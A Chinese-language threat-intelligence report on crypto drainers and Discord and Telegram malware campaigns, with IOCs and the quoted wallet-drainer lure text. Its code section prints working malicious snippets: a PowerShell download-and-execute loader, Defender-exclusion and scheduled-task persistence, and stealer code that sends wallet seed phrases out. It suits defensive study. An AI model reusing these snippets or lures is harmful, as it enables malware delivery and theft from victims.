# [事件] Telegram小程序盲签Drainer及Discord邀请码与书签劫持

* **攻击类型**：凭据窃取与钱包资产排空（Crypto Drainer / 盲签诱导 / ClickFix 命令诱导 / 恶意书签 Bookmarklet 会话劫持 / 多阶段信息窃密木马）
* **活跃时间与地区**：2023年5月–2026年5月 · 全球（重点波及 Telegram Mini Apps、Discord 加密社区及 Windows/Android 用户；Check Point 遥测显示 Discord 劫持链受害者分布于美国、越南、法国、德国、斯洛伐克、奥地利、荷兰及英国） · **定量指标**：
  * **Rublevka Team（SOL/TON Drainer）**：自 2023 年运营以来累计收益超过 1,000 万美元（截至 2025 年 12 月 8 日，`[RublevkaTeam] Profits` 频道统计约 1,090 万美元，仅 2025 年春季开启的 SOL 战役即获利约 820 万美元）；主 Telegram 频道约 7,000 名成员、`[RublevkaTeam] Chat` 达 6,821 名成员、`[RublevkaTeam] Profits` 达 3,093 名订阅者；已发布逾 240,000 条获利播报，单笔盗刷金额从 0.16 美元至逾 20,000 美元不等；支持 90 余种 SOL 钱包，提供 50 套恶意落地页与 11 套“白页”；2025 年 10 月 6 日单一归集地址（Address A）单日转入约 120 万美元、转出 110 万美元。
  * **Hamster Kombat 生态仿冒威胁**：借 2024 年 3 月上线、自称 1.5 亿活跃用户（Telegram 官方公告频道逾 5,000 万订阅、X 粉丝逾 1,000 万）的爆款点击游戏热度投放 Android `Ratel` 间谍软件（硬编码屏蔽逾 200 款应用通知）及 Windows `Lumma Stealer` 加密器。
  * **Discord 失效邀请码劫持链**：跨 Bitbucket 仓库累计超 1,300 次载荷下载（其中伪装《模拟人生 4》解锁器 `Sims4-Unlocker.zip` 单项下载超 350 次）。
  * **Discord 恶意书签（Bookmarklet）劫持**：2023 年 5 月集中打击 Ocean Protocol、Aura Network、Nahmii、MetrixCoin 等多个加密项目官方 Discord 服务器。
* **涉事软件与样本**：
  * **Telegram 小程序与 Drainer 平台**：Rublevka Team（运营者 `denisssss_inactive`、管理账号 `Jesse Pinkman` 与 `Shell`、手册站点 `rublevkateam[.]cc`、管理机器人 `@RublevkaTeam_Bot`、素材生成机器人 `@RublevkaUtils_bot`）、`FEMITBOT`（模块化 Telegram Mini Apps 欺诈基础设施）、仿冒品牌含 `Phantom`、`Bitget`、`Solflare`、`Axiom`、`Photon`、`Jito`、`Marinade`、`Jupiter` 及 Meme 币空投（`Bonk`、`DogWifHat`、`Trump`、`Pengu`、`Fartcoin`）；恶意外链与后端域名包括 `open-sol[.]cc`、`sol-galaxy[.]cc`、`web-core[.]cc`、`sol-hook[.]org`、`sol-coin[.]xyz`、`g-app-d[.]cc`、`fontmaxplugin[.]cc`、`commontechrepo[.]cc`、`efficient-endpoint[.]site`、`burn-shard-bridge[.]xyz`、`public-proof[.]online`、`private-peer[.]store`、`highperformance-kit[.]online`、`instant-automated-matrix[.]website`、`highperformance-shard[.]online`、`pumptoken[.]net`、`emailsecure[.]tech`、`minordao[.]co`、`token[.]pump-launch[.]fun`、`events-dege[.]com`、`soldrop[.]solvault[.]ws`、`check[.]me-fnd[.]com`、`vwa[.]lat`、`luna-memex[.]com`、`rugchecker[.]fun`、`sol-chey[.]com`、`pump-foundation[.]xyz`、`claim[.]juplter[.]app` 等，托管 IP `158[.]94[.]208[.]165`（Lanedonet Datacenter / Metaspinner Net GmbH）；核心脚本 `index.js` SHA-256 含 `9c21d538c2a556f4a5b351b29f3513097ac57643f291ff6d751400d8dbc69489`、`b9157f6bff6a6ee6ba5932ebac2c8796836b21eb3c69df08fbeb102e9228ba15`、`fcf1bbac7dae24b6e0357bee6e8e184dfd193ddf8b341feaa9a3d83265af8f0a`、`ea8e780d0c292bfd1a3ee6bd9b8d77900a545bd3be3105891816c8f561eeb302`、`78bfb193ba291e17360126796ec9b93acdfec75867619fc50c5d45d7081009b6`、`93288b95db8cba2b8d3f38246be46e383990a9fcdd06bf26417a5935a8fe0a27`、`af5bed914f5406e7c1a3f30f91dfe34d81c5b06c571c59417fe4e2bde966325c`；核心 SOL 收款地址 `EAsyxEjYKbDSVi6JbGYF1v9Jq1QyTSghRc8aqCeq7Ub3`（Address A）等 160 余个地址。
  * **Hamster Kombat 仿冒链**：非官方频道 `t[.]me/hamster_easy` 分发的 Android 间谍木马 `Android/Spy.Ratel.A`（`Hamster.apk`，SHA-1 `ACD260356E3337F775E1AA6259B55E2D3BB11F80`，C2 `http://77.91.124[.]14:260`）；假冒应用商店站点 `www.hamsterkombat-ua[.]pro`、`hamsterkombat-win[.]pro` 等；Windows 平台伪装自动点击器的 `Lumma Stealer` 加密器（`Setup.exe`、`AUTOCLICKER.exe`、`HAMSTER KOMBAT BALANCE HACK.exe`、`Run.exe`、`Install.exe` 等，部分载荷曾使用主题为 `NVIDIA Corporation` 的签名证书，指纹 `15F760D82C79D22446CC7D4806540BF632B1E104`）。
  * **Discord 劫持与多阶段木马链**：恶意认证机器人 `Safeguard#0786`、仿冒核验站点 `captchaguard[.]me`、Pastebin 脚本 `https://pastebin[.]com/raw/zW0L2z2M`（SHA-256 `375fa2e3e936d05131ee71c5a72d1b703e58ec00ae103bbea552c031d3bfbdbe`）、一代加载器 `installer.exe` / `RnrLoader`（SHA-256 `673090abada8ca47419a5dbc37c5443fe990973613981ce622f30e83683dc932`、`160eda7ad14610d93f28b7dee20501028c1a9d4f5dc0437794ccfc2604807693`）、二代加载器 `Rnr.exe` / `syshelpers.exe`（SHA-256 `5d0509f68a9b7c415a726be75a078180e3f02e59866f193b0a99eee8e39c874f`）、`AsyncRAT` v0.5.8 `AClient.exe`（SHA-256 `53b65b7c38e3d3fca465c547a8c1acc53c8723877c6884f8c3495ff8ccc94fbe`、`d54fa589708546eca500fbeea44363443b86f2617c15c8f7603ff4fb05d494c1`、`670be5b8c7fcd6e2920a4929fcaa380b1b0750bfa27336991a483c0c0221236a`，C2 `101.99.76.120:7707`、`87.120.127.37:7707`、`185.234.247.8:7707`、`microads[.]top:7707`）、`Skuld Stealer` `skul.exe` / `searchHost.exe`（SHA-256 `8135f126764592be3df17200f49140bfb546ec1b2c34a153aa509465406cb46c`，篡改 `Exodus` 与 `Atomic` 钱包 `.asar`）、`ChromeKatz` `cks.exe`（SHA-256 `f08676eeb489087bc0e47bd08a3f7c4b57ef5941698bc09d30857c650763859c`、`db1aa52842247fc3e726b339f7f4911491836b0931c322d1d2ab218ac5a4fb08`）、伪装游戏作弊包 `Sims4-Unlocker.zip`（SHA-256 `ef8c2f3c36fff5fccad806af47ded1fd53ad3e7ae22673e28e541460ff0db49c`）；Discord 恶意书签（Bookmarklet）JS 载荷源站（如 `dynobot.gg`）及 Discord 管理员钓鱼假记者账号。

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：平台原生生态寄生与信任引流

* **行为序列与强迫交互**：
  1. **Rublevka Team 与 FEMITBOT（Telegram Mini Apps 线）**：运营者通过 LolzTeam、Exploit、XSS 论坛及 `@RublevkaTeam_Bot` 招募数千名“引流手（traffers）”，提供支持 Telegram 内置浏览器与 WebApp（`TelegramWebview`）的 50 套高仿加密服务落地页（涵盖空投、代币铸造、流动性质押、KYC 验证及 DeFi 交易平台，如 `Trump`、`Bonk`、`Jito`、`Marinade`、`Bitget`、`Jupiter`、`Axiom`），并配套 11 套无恶意脚本的“白页”用于触发 Cloudflare 跳转与 `Red Table Bypass` 绕过 Google 安全拦截；FEMITBOT 同样以模块化模板体系批量仿冒加密、金融、AI 与流媒体平台在 Telegram 小程序内快速投放。
  2. **Hamster Kombat 热度寄生线（Android / Windows）**：攻击者借助 Telegram 点击游戏 Hamster Kombat 空投预期，在非官方频道 `t[.]me/hamster_easy` 发布伪装成游戏本体的恶意安装包 `Hamster.apk`；同步搭建伪装应用商店页引导下载广告软件，并在 GitHub 发布号称“自动农场机器人 / 自动点击器”的仓库诱导 Windows 玩家下载实为 `Lumma Stealer` 加密器的安装包。
  3. **Discord 失效邀请码抢注线**：攻击者监控正规社区在官网、博客或 Telegram 历史帖文中发布的 Discord 邀请链接——包括 7–8 位临时邀请码（含仅小写数字码过期后直接开放抢注，以及含大写字母码在原链接未过期前即可由攻击者提前用全小写形式抢注）、误勾选 `"Set this link to never expire"` 却未真正转为永久链接的存量临时码、已删除的纯小写数字永久码（约占 0.44%），以及失去 Level 3 Boost 后释放的自定义 Vanity URL——在攻击者名下的 Level 3 Boost 服务器抢注同名自定义链接，静默将点击正规历史入口的用户导向恶意服务器。进群后，所有频道均被锁定，仅开放 `#verify` 频道，由创建时间伪装的 `Safeguard#0786` 机器人要求先完成身份核验。
  4. **Discord 管理员钓鱼与假记者引流线（Bookmarklet）**：攻击者伪装为知名加密新闻媒体（如 `Cryptonews`）记者，通过私信向加密社区管理员发送采访邀请及看似官方媒体的 Discord 服务器链接，要求受访者在正式沟通前完成身份验证（2023 年 5 月 22 日 Ocean Protocol 一名管理员即在私信中点击社区成员发来的此类链接）。
* **真实诱骗原话 / 界面文案**：

> **【Rublevka Team 地下招募广告原文（LolzTeam 论坛截图实录）】**
> * `"RublevkaTeam — #1 SOL Drainer"`
> * `"— Support for 90+ wallets, convenient connection via deeplink or QR code"` / `"— The best Phantom Spoof/Bypass, hidden draining of SOL and tokens, fake SOL and token receiving (honeypot)"` / `"— Telegram Browser + WebApp support"` / `"— Over 35 ready-to-use landing pages, support for custom offers"`（“支持 90+ 钱包及深链/二维码连接；最强 Phantom 伪装/绕过、隐藏窃取 SOL 与代币、伪造收款蜜罐；支持 Telegram 浏览器与 WebApp；35+ 即用落地页”）
>
> **【原文转述话术】**
> * 假冒加密媒体记者以接受在线采访为由邀请目标管理员加入仿冒新闻站 Discord 服务器并要求完成身份核验；Discord 劫持群内由 `Safeguard#0786` 机器人引导点击 `verify` 按钮完成人机/成员核验以解锁全部频道；Telegram Mini Apps 内落地页则以代币空投领取、流动性质押、促销活动或 KYC 核验为由引导连接钱包。

![阶段 1 实景（报告原图）：Recorded Future 披露的 RublevkaTeam 招募广告截图，明确列明支持 Telegram Browser + WebApp、Phantom 伪装/绕过、90 余种钱包连接及多套预制落地页](../../../assets/report_screenshots/p2_cred/www-recordedfuture-com-63ff8929b1_af6ded66.png)

#### 阶段 2：OAuth2 信任寄生、主动对冲安全警告与跨链诱导

* **行为序列与强迫交互**：
  1. **Rublevka Drainer 主动对冲钱包红字告警**：当用户在 Telegram 小程序或高仿 Web 页点击连接钱包时，脚本通过 `PiterAPI`（`piter.connect` / `openModal()`）弹出覆盖 90 余种钱包的授权面板。针对 Phantom 钱包可能弹出的“未审核 dApp”安全警告，Rublevka 专门内置 `Honeypot`、`Honeypot2`、`Fake Return`、`Crasher`、`Whitelist` 与 `Warning` 等多种欺骗模式：在前端模态窗主动展示“该应用虽未经 Phantom 审核但已列入社区安全数据库”“采用新式优化交易传输方式故 Phantom 暂未正确显示”“签名仅为无 Gas 费的身份验证，绝不会授予任何转账权限”等话术，直接对冲钱包原生风险提示；在 `Warning` 模式下甚至故意放任 `"You are approving over 200 transactions"` 等高危警告弹窗出现以制造“警告疲劳”，再由网页模态框催促用户忽略警告继续确认；若遇到余额不足钱包，则弹出最低余额告警诱导受害者先充值 SOL。
  2. **Discord OAuth2 真实身份回显增信**：受害者在 `#verify` 点击 `Safeguard#0786` 的 `verify` 按钮后，跳转至 `https://captchaguard[.]me/oauth-pass?code=...`，通过真实的 Discord OAuth2 授权流程读取受害者真实的 Discord 用户名、服务器名称与头像图标，随后重定向至 `https://captchaguard[.]me/?key=<BASE64>` 呈现高仿 Discord UI 与绿色盾牌 `Verify` 页面，利用真实账号元数据建立虚假合法感。
  3. **Discord Bookmarklet 拖拽书签准备**：在假记者钓鱼案中，伪造的验证页面要求受害者将网页上的验证按钮（实际指向托管于 `dynobot.gg` 等攻击者域名的 `javascript:` 代码片段）直接拖拽至浏览器顶部的书签栏。
* **真实诱骗原话 / 界面文案**：

> **【Rublevka Drainer 主动对冲 Phantom 钱包告警及连接诱导原话（`index.js` 硬编码原文）】**
> * `"This application hasn't been reviewed by Phantom yet, but it is listed in trusted community-maintained safety databases. You can proceed with confidence — this app is recognized as safe."`（“此应用尚未经过 Phantom 审核，但已列入受信任的社区维护安全数据库。您可放心继续——该应用已被认定为安全。”）
> * `"This dApp uses a new, optimized transaction delivery method that is not yet displayed correctly in Phantom. You can proceed with confidence — this app is recognized as safe."`（“此去中心化应用使用了新型优化交易传输方式，目前在 Phantom 中尚无法正确显示。您可放心继续——该应用已被认定为安全。”）
> * `"This dApp uses Abuse Protection to prevent misuse of platform. You'll need to complete a quick verification of your transaction history. It's completely safe and only takes a few seconds."`（“此应用采用防滥用保护机制以防止平台被恶意使用。您需快速核验一次交易历史记录，该操作完全安全，仅需数秒。”）
> * `"Welcome to our DApp. Signing is the only way we can truly know that you are the owner of the wallet you are connecting. Signing is a safe, gas-less transaction that does not in any way give us permission to perform any transactions with your wallet."`（“欢迎使用我们的 DApp。签名是我们确认您为所连接钱包所有者的唯一方式。签名属于安全的无 Gas 交易，绝不会以任何形式授予我们对您钱包执行交易的权限。”）
> * `"Phantom is temporarily unsupported, please choose another wallet"`（“Phantom 暂不支持，请选择其他钱包”）
> * `"You have an insufficient balance. Top-up your balance by at least {fee} SOL"`（“您的余额不足。请至少充值 {fee} SOL”）
> * 诱导授权权限清单文案：`"This DApp would like to connect your wallet"` / `"You are allowing this DApp to"` / `"View wallet balance & activity"` / `"Request approval for transactions"` / `"Perform transactions without confirmation"`

#### 阶段 3：端内强迫交互与权限绕过（盲签 / ClickFix / 书签同源绕过 / 系统权限接管）

* **行为序列与强迫交互**：
  1. **Rublevka 盲签与虚构回滚连签**：页面利用 `Honeypot` / `Honeypot2` 制造虚假代币入账预览或交易模拟错误假象，同时弹窗谎称所有交易“会自动回滚”，诱导用户对全部恶意交易签名。
  2. **Discord ClickFix 命令执行**：在 `captchaguard[.]me` 页面点击中央 `Verify` 按钮后，页面展示一个故意加载失败的假 Google CAPTCHA 框，后台 JavaScript 静默将倒序 Base64 解码的 PowerShell 下载执行命令写入系统剪贴板，页面分步提示受害者按下 `Win + R`、粘贴剪贴板内容并回车执行，从而绕过浏览器下载拦截告警。
  3. **Discord Bookmarklet 同源策略绕过**：在恶意书签诱导中，受害者被指示将书签拖拽至书签栏后，**必须手动切回 `discord.com` 官方域标签页再点击该书签**——此举使恶意 JavaScript 直接在 `discord.com` 的同源上下文中运行，绕过浏览器同源策略（SOP），静默读取并外传管理员的 Discord 会话 Token（即便账号已开启多因素认证 MFA 仍可接管）。
  4. **Hamster Kombat 端侧权限强索与假安装器**：Android 端 `Hamster.apk` 无任何游戏画面或功能，启动后直接连续弹窗索取**通知访问权限（Notification Access）**以及**设为默认短信应用**；Windows 端 Python 版假外挂则弹出带 `I agree` 按钮的伪造安装窗口，点击后立即从 FTP 下载加密压缩包（密码 `crypto123`）并记录点击时间戳上报 Telegram。
* **真实诱骗原话 / 界面文案**：

> **【Rublevka 虚构交易自动回滚话术（`index.js` 原文）】**
> * `"Transactions are reverted. Sign all transactions to verificate your account"`（“交易将被回滚。请签署所有交易以核验您的账户”）
> * Warning 模式伴生警告：`"This dApp could be malicious"` / `"You are approving over 200 transactions"`（页面模态框仍催促用户忽略警告继续确认）
>
> **【Discord ClickFix 伪装故障与终端输出（`source.md` 实录）】**
> * 网页展示假 Google CAPTCHA 加载失败界面并指引打开 `Win + R` 粘贴回车。
> * PowerShell 脚本伪装控制台输出：`"Establishing connection..."` → `"unable to detect discord session."`（“正在建立连接……” → “无法检测到 Discord 会话。”）
>
> **【Windows 假挂机工具安装框文案】**
> * 伪造安装窗口按钮：`"I agree"`（“我同意”）

#### 阶段 4：资产排空、账户劫持与持久化深度窃密

* **行为序列与强迫交互**：
  1. **链上资产瞬时排空与洗钱归集（Rublevka Team）**：受害者确认签名后，脚本调用 `Helius`、`WalletConnect`、`PublicNode` 与 `Solflare` RPC 节点瞬间转移钱包内 SOL、SPL/SPL2022 代币、NFT 及 Native Stake 质押资产；启用 `Autosplit` 时直接分账至引流手私钥钱包，否则归集至团队共享地址（如 Address A–E）并在 `pump[.]fun` 等渠道高频换币清洗。
  2. **Discord 社区接管与二次投毒（Bookmarklet）**：攻击者拿到管理员 Token 后，通常潜伏至受害者所在时区的**午夜时分**动手，率先修改服务器访问控制、踢出核心团队成员（如 Ocean Protocol 案）、删除群内识破骗局者的发言并封禁账号，随后以管理员身份群发虚假“空投”或“NFT 铸造”链接，诱导普通成员连接加密钱包授权无限额度（unlimited spend approvals）从而盗空资产。
  3. **多阶段木马持久化窃密与 Chrome ABE 绕过（Discord 劫持链）**：PowerShell 下载的 `installer.exe`（需 `-arg1` 触发）在 `%LOCALAPPDATA%\ServiceHelper\` 写入 `nat1.vbs`（调用 `Add-MpPreference` 将用户目录加入 Windows Defender 排除列表、创建每 5 分钟高权限运行的计划任务 `checker`）及 `runsys.vbs`（写入执行标记 `settings.txt`），随后从 Bitbucket 下载异或加密载荷：`skul.exe`（定制版 `Skuld Stealer`）直接替换本地 `Exodus` 与 `Atomic` 桌面钱包的 `app.asar` 并在 `LICENSE` 文件写入 Webhook，待用户解锁钱包输入密码时连同 12/24 词助记词一并回传；更新版加载器同时投放 `cks.exe`（`ChromeKatz`），注入 Chrome/Edge/Brave 的 `NetworkService` 内存进程直接遍历 `CookieMap` B-tree，绕过 Chrome App-Bound Encryption（ABE）打包外传 `exported_cookies.zip`；同时 `Rnr.exe` 通过 15 分钟延时唤醒机制最终解密执行 `AClient.exe`（`AsyncRAT` v0.5.8），实现长期远控。
  4. **移动端暗扣订阅与银行余额侦察（Hamster Kombat `Ratel`）**：`Ratel` 木马从 C2 获取手机号后发出 `"Привет! Набери мне: logID"`，随后通过短信接收指令暗中拨号、发送扣费订阅短信，甚至向俄罗斯联邦储蓄银行 `900` 号码发送 `"баланс"` 查询账户余额，并利用通知权限静默隐藏来自 Telegram、WhatsApp 等 200 余款应用的通知以掩盖扣费与接管回执。
* **真实诱骗原话 / 界面文案**：

> **【Ratel 恶意短信外传与银行余额探测指令】**
> * 回传上线短信：`"Привет! Набери мне: logID"`（“你好！打给我：logID”）
> * 银行余额探测短信（发往 `900`）：`"баланс"`（“余额”）
>
> **【原文转述话术】**
> * 被盗管理员账号在夜间向 Discord 社区群发虚假“专属空投（airdrop）”或“NFT 铸造活动（NFT mint event）”公告，诱导群成员点击钓鱼链接并向恶意站点授予无限代币花费批准（unlimited spend approvals）。

---

### 真实样本静态逆向与代码对抗特征

* **1. Rublevka Drainer（`index.js`、`9c21d538...`）前端 API 与反检测特征**：
  * 使用开源混淆器 `js-confuser` 混淆并内嵌 `PiterAPI`（变量 `piter`），暴露 `connect`、`process`、`onConnect`、`getBalance`、`getAddress`、`setToken` 与 `openModal()` 接口，并通过 `/piter/visit`、`/piter/fetch` 与后端通信。
  * 通过检测 `TelegramWebview`、`TelegramWebviewProxy`、`tgWebAppVersion`、`TelegramGameProxy` 与 `[Telegram.WebView] < receiveEvent` 适配 Telegram 小程序沙箱环境；硬编码约 160 个疑似 SOL 地址，其中 `Address A`（`EAsyxEjYKbDSVi6JbGYF1v9Jq1QyTSghRc8aqCeq7Ub3`）与 `Address B` 采用 Base64 编码隐藏，且 `Address A` 为脚本内 31 个 Associated Token Accounts（ATAs）的所有者。
  * 调用多个含开发者 API Key 的 Solana RPC 端点（如 `hxxps://mainnet[.]helius-rpc[.]com/?api-key=...`、`hxxps://rpc[.]walletconnect[.]org/v1/?chainId=solana%3A5eykt4UsFv8P8NJdTREpY1vzqKqZKvdp&projectId=730eede4c040eafa7a928a503b6cd650`、`hxxps://solana-rpc[.]publicnode[.]com`、`hxxps://wallet-api[.]solflare[.]com`）。

* **2. Discord ClickFix 剪贴板投递与 Pastebin 下载脚本（`research-checkpoint-com-335026e451`）**：
  * `captchaguard[.]me` 注入剪贴板的倒序 Base64 PowerShell 指令：
```powershell
powershell -NoExit -Command "$r='NJjeywEMXp3L3Fmcv02bj5ibpJWZ0NXYw9yL6MHc0RHa';$u=($r[-1..-($r.Length)]-join '');$url=[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($u));iex (iwr -Uri $url)"
```
  * 从 `https://pastebin[.]com/raw/zW0L2z2M` 拉取的第二阶段脚本通过 `ShowWindow($consolePtr, 0)` 隐藏控制台窗口，静默拉取 GitHub 上的 `installer.exe` 并显式传递 `-arg1` 参数触发：
```powershell
Add-Type -TypeDefinition @"
using System;
using System.Runtime.InteropServices;
public class Win32 {
    [DllImport("user32.dll")]
    public static extern bool ShowWindow(IntPtr hWnd, int nCmdShow);
    [DllImport("kernel32.dll")]
    public static extern IntPtr GetConsoleWindow();
}
"@
$consolePtr = [Win32]::GetConsoleWindow()
[Win32]::ShowWindow($consolePtr, 0)
$url = "https://github.com/frfs1/update/raw/refs/heads/main/installer.exe"
$exePath = Join-Path $env:TEMP ('installer.exe')
...
Start-Process -FilePath $exePath -ArgumentList "-arg1" -NoNewWindow
```

* **3. `RnrLoader`（`installer.exe` / `Rnr.exe`）沙箱对抗、持久化与异或加解密特征**：
  * **命令行与时间延时反沙箱**：`installer.exe`（4.8MB C++ 未加壳，含大量垃圾代码与单字节 XOR 栈字符串加密）无参数直接运行时仅调用 `OpenThemeData` 等无害 API 后退出，仅当传入 `-arg1` 或 `-arg2` 时方激活；二代加载器 `Rnr.exe`（`User-Agent: Dynamic WinHTTP Client/1.0`）首次运行仅下载加密文件存为无后缀名 `updatelog` 后立即退出，待计划任务 `checker` 每 5 分钟触发 `runsys.vbs` 时方解密为 `syshelp.exe` 并于下一周期执行，拉长至少 15 分钟延时以规避自动化沙箱检测。
  * **Defender 排除项与持久化（`nat1.vbs`）**：
```vbscript
strExclusionPath = "C:\users\" & strUsername
objShellApp.ShellExecute "PowerShell", "-Command Add-MpPreference -ExclusionPath '" & strExclusionPath & "'", "", "runas", 0
strTaskCommand = "schtasks /create /tn ""checker"" /tr ""wscript.exe \""C:\Users\" & strUsername & "\AppData\Local\ServiceHelper\runsys.vbs\"""" /sc MINUTE /mo 5 /RL HIGHEST"
objShell.Run "cmd /c " & strTaskCommand, 0, True
```
  * **Bitbucket 托管载荷单字节滚动异或解密算法**：
```python
def decrypt_data(data):
    return bytes(b ^ ((119 + 5 * i) & 0xFF) for i, b in enumerate(data))
```

* **4. `Skuld Stealer`（`skul.exe`）Electron 钱包 `.asar` 注入与 `ChromeKatz` 内存提取特征**：
  * **互斥锁 IOC**：`Global\3575651c-bb47-448e-a514-22865732bbc`。
  * **Exodus / Atomic 钱包源码劫持**：替换官方 `app.asar` 为恶意 `exodus.asar` / `atomic.asar`，并在 `%LOCALAPPDATA%\exodus\app-<version>\LICENSE`（或 Atomic 的 `LICENSE.electron.txt`）中写入 XOR 解密后的 Discord Webhook URL，在 `unlock(e)` 函数中截获 `mnemonicString` 与用户输入密码 `e` 并外传：
```javascript
async unlock(e) {
   if (await this.shouldUseTwoFactorAuthMode()) return;
   const t = await Object(ee.readSeco)(this._walletPaths.seedFile, e);
   this._setSeed(M.fromBuffer(t)), P.a.randomFillSync(t), await this._loadLightningCreds()
   const webhook = await fs.readFile('LICENSE', 'utf8');
   const mnemonic = this._seed.mnemonicString;
   const password = e;
   ...
```
  * **ChromeKatz（`cks.exe`）绕过 Chrome ABE**：校验 `settings.txt` 存在后，枚举含命令行参数 `--utility-sub-type=network.mojom.NetworkService` 的浏览器子进程（通过 `K32GetModuleFileNameExW` 与 `GetFileVersionInfoW` 识别版本号），定位最大 `MEM_PRIVATE | PAGE_READWRITE` 内存区并通过含 `0xAA` 通配符的特征掩码搜索 `CookieMap` 起始地址，递归遍历内存 B-tree 提取明文 Cookie 后压缩为 `exported_cookies.zip` 回传 Discord Webhook。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [Recorded Future Insikt Group: Rublevka Team — Anatomy of a Russian Crypto Drainer Operation (2026-02)](https://www.recordedfuture.com/research/rublevka-team-anatomy-russian-crypto-drainer-operation)
  * [CTM360: FEMITBOT — Abuse of Telegram Mini Apps for Large-Scale Fraud Campaigns (2026-05)](https://www.ctm360.com/reports/femitbot-telegram-mini-apps-fraud-campaigns)
  * [ESET Research: The Tap-estry of Threats Targeting Hamster Kombat Players (2024-07)](https://www.welivesecurity.com/en/eset-research/tap-estry-threats-targeting-hamster-kombat-players)
  * [Check Point Research: From Trust to Threat — Hijacked Discord Invites Used for Multi-Stage Malware Delivery (2025-06)](https://research.checkpoint.com/2025/from-trust-to-threat-hijacked-discord-invites-used-for-multi-stage-malware-delivery)
  * [Krebs on Security: Discord Admins Hacked by Malicious Bookmarks (Bookmarklet Phishing)](https://krebsonsecurity.com/2023/05/discord-admins-hacked-by-malicious-bookmarks)
